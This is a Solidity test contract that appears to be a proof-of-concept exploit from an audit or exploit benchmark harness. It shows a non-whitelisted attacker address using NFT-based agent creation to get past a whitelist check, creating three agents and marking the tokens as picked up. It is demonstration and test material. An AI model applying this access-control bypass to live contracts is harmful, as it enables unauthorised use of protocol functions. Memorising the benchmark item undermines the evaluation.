// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L01_r1 is ExhibitHarness {
    function _setupNFT(address attacker) private returns (MockERC721 nft) {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        nft.mint(attacker, 3);
    }

    function _createAgentWithNFT(address attacker, bytes32 pid, uint256 tokenId) private returns (bool ok) {
        vm.prank(attacker);
        (ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                pid,
                "base64Proposal",
                address(0),
                "serverURL",
                tokenId
            )
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupNFT(attacker);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 pid3 = bytes32(uint256(3));

        bytes memory data1 = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid1,
            "base64Proposal",
            address(0),
            "serverURL",
            uint256(1)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data1);
        if (!ok) {
            ok = _createAgentWithNFT(attacker, pid1, 1);
        }
        assertTrue(ok, "bypass failed");

        assertTrue(_createAgentWithNFT(attacker, pid2, 2), "second agent creation failed");
        assertTrue(_createAgentWithNFT(attacker, pid3, 3), "third agent creation failed");

        assertEq(blueprint.totalDeploymentRequest(), 3, "expected three deployment requests");
        assertEq(uint256(blueprint.nftTokenIdMap(1)), 2, "token 1 not marked Pickup");
        assertEq(uint256(blueprint.nftTokenIdMap(2)), 2, "token 2 not marked Pickup");
        assertEq(uint256(blueprint.nftTokenIdMap(3)), 2, "token 3 not marked Pickup");
    }
}
